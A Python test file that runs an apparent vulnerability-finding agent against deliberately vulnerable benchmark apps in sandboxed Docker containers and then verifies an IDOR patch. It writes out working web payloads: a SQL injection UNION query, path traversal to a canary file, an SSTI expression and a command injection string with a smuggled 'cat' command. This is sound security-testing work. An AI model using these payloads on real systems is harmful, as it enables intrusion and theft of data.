"""Live Docker E2E test verifying container isolation, deterministic oracles, and patch reload."""

from __future__ import annotations

import shutil
from pathlib import Path

import docker
import pytest

from web_vuln_agent.mcp_servers import PatchToolService, SandboxToolService
from web_vuln_agent.sandbox import DockerSandboxRunner, SandboxConfig


def _docker_available() -> bool:
    try:
        client = docker.from_env()
        client.ping()
        return True
    except Exception:
        return False


@pytest.mark.docker
@pytest.mark.skipif(not _docker_available(), reason="Docker daemon not reachable")
async def test_live_docker_e2e_idor_sqli_ssrf_and_patch_reload(
    vuln_flask_app_path: Path,
    tmp_path: Path,
) -> None:
    """Build and run vuln_flask_app in a real hardened Docker container and prove full loop."""
    repo_copy = tmp_path / "vuln_flask_live"
    shutil.copytree(vuln_flask_app_path, repo_copy)

    runner = DockerSandboxRunner(
        SandboxConfig(
            startup_timeout_s=45.0,
            disable_outbound=True,
            allow_host_oob=True,
            read_only_root=True,
            drop_all_caps=True,
        )
    )
    sandbox_svc = SandboxToolService(
        runner=runner,
        identities={
            "attacker": {"X-Auth-Token": "token-alice"},
            "victim": {"X-Auth-Token": "token-bob"},
        },
    )
    patch_svc = PatchToolService(repo_copy, sandbox_service=sandbox_svc)

    try:
        start_info = await sandbox_svc.start_app(str(repo_copy))
        assert start_info["status"] == "running"
        assert sandbox_svc.session is not None

        # 1. Confirm REAL IDOR against running Flask container (identity-bound + baseline!)
        sandbox_svc.set_oracle_context(
            {
                "victim_canary": "CANARY_BOB_ORDER_SECRET_102",
                "attacker_canary": "ALICE_PRIVATE_NOTE_101",
                "canary_markers": ["CANARY_BOB_ORDER_SECRET_102"],
            }
        )
        idor_poc = [
            {
                "method": "GET",
                "path": "/api/orders/102",
                "session_name": "attacker",
            }
        ]
        idor_base = await sandbox_svc.http_probe(
            "GET",
            "/api/orders/101",
            session_name="attacker",
        )
        idor_resp = await sandbox_svc.http_probe(
            "GET",
            "/api/orders/102",
            session_name="attacker",
        )
        assert idor_resp["status_code"] == 200
        idor_oracle = sandbox_svc.check_oracle(
            vuln_type="idor",
            probe_id=idor_resp["probe_id"],
            baseline_probe_id=idor_base["probe_id"],
        )
        assert idor_oracle["confirmed"] is True
        assert idor_oracle["details"]["identity_bound"] is True

        # 2. Confirm REAL SQLi against running Flask container (differential vs baseline)
        base_sqli = await sandbox_svc.http_probe(
            "GET",
            "/api/orders/search",
            session_name="attacker",
            params={"q": "Keyboard"},
        )
        probe_sqli = await sandbox_svc.http_probe(
            "GET",
            "/api/orders/search",
            session_name="attacker",
            params={"q": "' UNION SELECT 1, 2, secret_note FROM orders --"},
        )
        sqli_oracle = sandbox_svc.check_oracle(
            vuln_type="sqli",
            probe_id=probe_sqli["probe_id"],
            baseline_probe_id=base_sqli["probe_id"],
        )
        assert sqli_oracle["confirmed"] is True

        # 3. Confirm REAL SSRF from inside isolated container to host bridge LocalOOBListener
        oob_info = await sandbox_svc.start_oob_listener()
        token = "docker-ssrf-check-771"
        oob_url = f"{oob_info['base_url']}/cb/{token}"
        ssrf_resp = await sandbox_svc.http_probe(
            "POST",
            "/api/preview/fetch",
            session_name="attacker",
            json_body={"url": oob_url},
        )
        ssrf_oracle = sandbox_svc.check_oracle(
            vuln_type="ssrf",
            probe_id=ssrf_resp["probe_id"],
            expected_token=token,
        )
        assert ssrf_oracle["confirmed"] is True

        # 4. Apply REAL minimal IDOR patch, rebuild/restart container, and verify dual regression!
        old_code = (
            '    order = fetch_order_by_id(order_id)\n'
            '    if order is None:\n'
            '        return jsonify({"error": "order not found"}), 404\n'
            '    return jsonify({"order": order})'
        )
        new_code = (
            '    order = fetch_order_by_id(order_id)\n'
            '    if order is None:\n'
            '        return jsonify({"error": "order not found"}), 404\n'
            '    if order["owner_id"] != g.current_user["id"]:\n'
            '        return jsonify({"error": "forbidden"}), 403\n'
            '    return jsonify({"order": order})'
        )
        patch_out = patch_svc.apply_patch("routes/orders.py", old_code, new_code)
        assert patch_out["applied"] is True

        reload_info = await sandbox_svc.restart_app()
        assert reload_info["restarted"] is True

        rerun = await patch_svc.rerun_poc(
            poc_requests=idor_poc,
            vuln_type="idor",
            oracle_kwargs={
                "victim_canary": "CANARY_BOB_ORDER_SECRET_102",
                "attacker_canary": "ALICE_PRIVATE_NOTE_101",
            },
        )
        assert rerun["poc_blocked"] is True
        assert rerun["last_status_code"] == 403

        smoke = await patch_svc.run_tests(
            command="python3 -m unittest --help",
            smoke_requests=[
                {"method": "GET", "path": "/health", "expected_status": 200},
                {
                    "method": "GET",
                    "path": "/api/orders/mine",
                    "session_name": "attacker",
                    "expected_status": 200,
                },
            ],
        )
        assert smoke["passed"] is True
        assert smoke["execution_env"] == "docker_sandbox"
    finally:
        await sandbox_svc.stop_app()


@pytest.mark.docker
@pytest.mark.skipif(not _docker_available(), reason="Docker daemon not reachable")
async def test_live_docker_e2e_fastapi_path_traversal_and_ssti() -> None:
    """Build and run fastapi_files in a real Docker sandbox and confirm Path Traversal + SSTI."""
    target_dir = Path("benchmarks/targets/fastapi_files")
    runner = DockerSandboxRunner(
        SandboxConfig(
            startup_timeout_s=45.0,
            disable_outbound=True,
            allow_host_oob=True,
            read_only_root=True,
            drop_all_caps=True,
        )
    )
    sandbox_svc = SandboxToolService(runner=runner)
    try:
        start_info = await sandbox_svc.start_app(str(target_dir))
        assert start_info["status"] == "running"

        # 1. Confirm REAL Path Traversal reading container's dynamically seeded /tmp/canary_secret
        pt_resp = await sandbox_svc.http_probe(
            "GET",
            "/api/v1/files/read",
            headers={"X-Auth-Token": "token-alice"},
            params={"name": "../canary_secret"},
        )
        assert pt_resp["status_code"] == 200
        pt_oracle = sandbox_svc.check_oracle(
            vuln_type="path_traversal",
            probe_id=pt_resp["probe_id"],
        )
        assert pt_oracle["confirmed"] is True

        # 2. Confirm REAL SSTI with server-issued high-entropy challenge + baseline
        ch = sandbox_svc.get_ssti_challenge()
        ch_expr = f"{{{{{ch['left']}*{ch['right']}}}}}"
        ch_product = str(ch["left"] * ch["right"])
        ssti_base = await sandbox_svc.http_probe(
            "POST",
            "/api/v1/greet",
            headers={"X-Auth-Token": "token-alice"},
            json_body={"template": "Hello benign user"},
        )
        ssti_resp = await sandbox_svc.http_probe(
            "POST",
            "/api/v1/greet",
            headers={"X-Auth-Token": "token-alice"},
            json_body={"template": f"Hello {ch_expr}"},
        )
        assert ssti_resp["status_code"] == 200
        ssti_oracle = sandbox_svc.check_oracle(
            vuln_type="ssti",
            probe_id=ssti_resp["probe_id"],
            baseline_probe_id=ssti_base["probe_id"],
            raw_expr=ch_expr,
            evaluated_marker=ch_product,
        )
        assert ssti_oracle["confirmed"] is True
    finally:
        await sandbox_svc.stop_app()


@pytest.mark.docker
@pytest.mark.skipif(not _docker_available(), reason="Docker daemon not reachable")
async def test_live_docker_e2e_go_gin_idor_and_cmd_injection() -> None:
    """Build and run go_gin_ops in a real hardened Docker container and confirm IDOR + RCE."""
    target_dir = Path("benchmarks/targets/go_gin_ops")
    runner = DockerSandboxRunner(
        SandboxConfig(
            startup_timeout_s=60.0,
            disable_outbound=True,
            allow_host_oob=True,
            read_only_root=True,
            drop_all_caps=True,
        )
    )
    sandbox_svc = SandboxToolService(
        runner=runner,
        identities={
            "attacker": {"X-Auth-Token": "token-alice"},
            "victim": {"X-Auth-Token": "token-bob"},
        },
    )
    try:
        start_info = await sandbox_svc.start_app(str(target_dir))
        assert start_info["status"] == "running"

        # 1. Identity-bound IDOR against Go/Gin container
        sandbox_svc.set_oracle_context(
            {
                "victim_canary": "CANARY_BOB_GO_TICKET_202",
                "attacker_canary": "ALICE_TICKET_201",
            }
        )
        base_resp = await sandbox_svc.http_probe(
            "GET", "/api/v1/tickets/201", session_name="attacker"
        )
        idor_resp = await sandbox_svc.http_probe(
            "GET", "/api/v1/tickets/202", session_name="attacker"
        )
        assert idor_resp["status_code"] == 200
        idor_oracle = sandbox_svc.check_oracle(
            vuln_type="idor",
            probe_id=idor_resp["probe_id"],
            baseline_probe_id=base_resp["probe_id"],
        )
        assert idor_oracle["confirmed"] is True
        assert idor_oracle["details"]["identity_bound"] is True

        # 2. Command Injection reading container's dynamically seeded /tmp/canary_secret
        cmd_resp = await sandbox_svc.http_probe(
            "POST",
            "/api/v1/diag/ping",
            session_name="attacker",
            json_body={"host": "127.0.0.1; cat /tmp/canary_secret"},
        )
        assert cmd_resp["status_code"] == 200
        cmd_oracle = sandbox_svc.check_oracle(
            vuln_type="cmd_injection",
            probe_id=cmd_resp["probe_id"],
        )
        assert cmd_oracle["confirmed"] is True
    finally:
        await sandbox_svc.stop_app()


@pytest.mark.docker
@pytest.mark.skipif(not _docker_available(), reason="Docker daemon not reachable")
async def test_live_docker_e2e_express_ssrf_and_path_traversal() -> None:
    """Build and run express_webhooks in a real Docker container and confirm SSRF + Traversal."""
    target_dir = Path("benchmarks/targets/express_webhooks")
    runner = DockerSandboxRunner(
        SandboxConfig(
            startup_timeout_s=60.0,
            disable_outbound=True,
            allow_host_oob=True,
            read_only_root=True,
            drop_all_caps=True,
        )
    )
    sandbox_svc = SandboxToolService(
        runner=runner,
        identities={
            "attacker": {"X-Auth-Token": "token-alice"},
            "victim": {"X-Auth-Token": "token-bob"},
        },
    )
    try:
        start_info = await sandbox_svc.start_app(str(target_dir))
        assert start_info["status"] == "running"

        # 1. Real SSRF from Node/Express container to host bridge LocalOOBListener
        oob_info = await sandbox_svc.start_oob_listener()
        token = "express-ssrf-check-882"
        oob_url = f"{oob_info['base_url']}/cb/{token}"
        ssrf_resp = await sandbox_svc.http_probe(
            "POST",
            "/api/webhooks/test",
            session_name="attacker",
            json_body={"url": oob_url},
        )
        ssrf_oracle = sandbox_svc.check_oracle(
            vuln_type="ssrf",
            probe_id=ssrf_resp["probe_id"],
            expected_token=token,
        )
        assert ssrf_oracle["confirmed"] is True

        # 2. Real Path Traversal reading container's dynamically seeded /tmp/canary_secret
        pt_resp = await sandbox_svc.http_probe(
            "GET",
            "/api/webhooks/template",
            session_name="attacker",
            params={"name": "../canary_secret"},
        )
        assert pt_resp["status_code"] == 200
        pt_oracle = sandbox_svc.check_oracle(
            vuln_type="path_traversal",
            probe_id=pt_resp["probe_id"],
        )
        assert pt_oracle["confirmed"] is True
    finally:
        await sandbox_svc.stop_app()
